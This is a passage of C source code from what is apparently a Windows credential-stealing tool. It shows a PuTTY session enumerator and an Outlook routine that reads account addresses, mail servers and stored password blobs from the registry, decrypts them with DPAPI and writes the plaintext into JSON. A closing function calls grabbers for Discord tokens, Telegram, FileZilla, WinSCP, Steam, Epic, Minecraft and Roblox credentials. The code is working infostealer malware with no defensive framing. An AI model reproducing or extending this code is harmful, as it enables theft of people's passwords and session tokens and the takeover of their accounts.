    DWORD subkey_len;

    while (1) {
        subkey_len = sizeof(subkey);
        if (RegEnumKeyExA(hSessions, idx++, subkey, &subkey_len, NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
            break;

        HKEY hSession;
        if (RegOpenKeyExA(hSessions, subkey, 0, KEY_READ, &hSession) != ERROR_SUCCESS)
            continue;

        char hostname[256] = "", username[256] = "";
        DWORD port = 0;
        DWORD vsize;

        vsize = sizeof(hostname);
        RegQueryValueExA(hSession, "HostName", NULL, NULL, (BYTE *)hostname, &vsize);
        vsize = sizeof(username);
        RegQueryValueExA(hSession, "UserName", NULL, NULL, (BYTE *)username, &vsize);
        vsize = sizeof(port);
        RegQueryValueExA(hSession, "PortNumber", NULL, NULL, (BYTE *)&port, &vsize);

        RegCloseKey(hSession);

        if (hostname[0]) {
            jb_begin_obj(j);
            jb_kv(j, "session", subkey);
            jb_kv(j, "host", hostname);
            jb_kv_int(j, "port", (int)port);
            jb_kv(j, "user", username);
            jb_end_obj(j);
        }
    }

    RegCloseKey(hSessions);
    jb_end_arr(j);
}

/* ── Outlook ───────────────────────────────────────────────────────── */

static void grab_outlook(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_arr(j, "outlook");

    /* Try Outlook 16.0 (Office 2016+) profiles */
    HKEY hProfiles;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                      "SOFTWARE\\Microsoft\\Office\\16.0\\Outlook\\Profiles",
                      0, KEY_READ, &hProfiles) != ERROR_SUCCESS) {
        /* Try older versions */
        if (RegOpenKeyExA(HKEY_CURRENT_USER,
                          "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows Messaging Subsystem\\Profiles",
                          0, KEY_READ, &hProfiles) != ERROR_SUCCESS) {
            jb_end_arr(j);
            return;
        }
    }

    char profile_name[256];
    DWORD pidx = 0;
    DWORD pname_len;

    while (1) {
        pname_len = sizeof(profile_name);
        if (RegEnumKeyExA(hProfiles, pidx++, profile_name, &pname_len, NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
            break;

        /* Each profile has sub-keys for accounts */
        HKEY hProfile;
        if (RegOpenKeyExA(hProfiles, profile_name, 0, KEY_READ, &hProfile) != ERROR_SUCCESS)
            continue;

        /* Enumerate account sub-keys */
        char acct_key[256];
        DWORD aidx = 0;
        DWORD aname_len;

        while (1) {
            aname_len = sizeof(acct_key);
            if (RegEnumKeyExA(hProfile, aidx++, acct_key, &aname_len, NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
                break;

            HKEY hAcct;
            if (RegOpenKeyExA(hProfile, acct_key, 0, KEY_READ, &hAcct) != ERROR_SUCCESS)
                continue;

            char email[256] = "", server[256] = "";
            BYTE pass_blob[512];
            DWORD vsize, vtype;

            vsize = sizeof(email);
            RegQueryValueExA(hAcct, "Email", NULL, NULL, (BYTE *)email, &vsize);
            if (!email[0]) {
                vsize = sizeof(email);
                RegQueryValueExA(hAcct, "Account Name", NULL, NULL, (BYTE *)email, &vsize);
            }

            vsize = sizeof(server);
            RegQueryValueExA(hAcct, "POP3 Server", NULL, NULL, (BYTE *)server, &vsize);
            if (!server[0]) {
                vsize = sizeof(server);
                RegQueryValueExA(hAcct, "IMAP Server", NULL, NULL, (BYTE *)server, &vsize);
            }
            if (!server[0]) {
                vsize = sizeof(server);
                RegQueryValueExA(hAcct, "SMTP Server", NULL, NULL, (BYTE *)server, &vsize);
            }

            /* Password is stored as encrypted binary blob */
            char password[256] = "";
            vsize = sizeof(pass_blob);
            vtype = 0;
            if (RegQueryValueExA(hAcct, "POP3 Password", NULL, &vtype, pass_blob, &vsize) == ERROR_SUCCESS ||
                RegQueryValueExA(hAcct, "IMAP Password", NULL, &vtype, pass_blob, &vsize) == ERROR_SUCCESS ||
                RegQueryValueExA(hAcct, "SMTP Password", NULL, &vtype, pass_blob, &vsize) == ERROR_SUCCESS) {
                /* Try DPAPI decrypt */
                if (load_crypt32_apps() == 0) {
                    DATA_BLOB in_blob, out_blob;
                    in_blob.pbData = pass_blob;
                    in_blob.cbData = vsize;
                    if (pfn_CryptUnprotectData_apps(&in_blob, NULL, NULL, NULL, NULL, 0, &out_blob)) {
                        size_t cplen = out_blob.cbData;
                        if (cplen >= sizeof(password)) cplen = sizeof(password) - 1;
                        memcpy(password, out_blob.pbData, cplen);
                        password[cplen] = '\0';
                        LocalFree(out_blob.pbData);
                    }
                }
            }

            RegCloseKey(hAcct);

            if (email[0] || server[0]) {
                jb_begin_obj(j);
                jb_kv(j, "profile", profile_name);
                jb_kv(j, "account", email);
                jb_kv(j, "server", server);
                jb_kv(j, "password", password);
                jb_end_obj(j);
            }
        }

        RegCloseKey(hProfile);
    }

    RegCloseKey(hProfiles);
    jb_end_arr(j);
}

/* ── Public interface ──────────────────────────────────────────────── */

void creds_grab_apps(json_buf_t *j, json_buf_t *errors) {
    grab_discord_tokens(j, errors);
    grab_telegram(j, errors);
    grab_filezilla(j, errors);
    grab_winscp(j, errors);
    grab_putty(j, errors);
    grab_outlook(j, errors);
    grab_steam(j, errors);
    grab_epic(j, errors);
    grab_minecraft(j, errors);
    grab_roblox(j, errors);
}
